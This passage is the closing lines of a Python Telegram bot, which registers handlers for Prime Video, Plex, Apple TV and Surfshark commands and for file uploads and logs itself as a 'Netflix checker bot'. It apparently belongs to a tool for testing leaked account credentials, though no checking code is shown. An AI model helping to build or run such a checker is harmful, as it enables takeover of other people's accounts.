    app.add_handler(CommandHandler("primevideo", cmd_primevideo))
    app.add_handler(CommandHandler("plex", cmd_plex))
    app.add_handler(CommandHandler("appletv", cmd_appletv))
    app.add_handler(CommandHandler("surfshark", cmd_surfshark))
    app.add_handler(CallbackQueryHandler(on_button))
    app.add_handler(MessageHandler(filters.Document.ALL, on_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND,
                                   on_text))
    app.add_error_handler(_on_error)
    log.info("Netflix checker bot starting (polling)")
    app.run_polling()


if __name__ == "__main__":
    main()
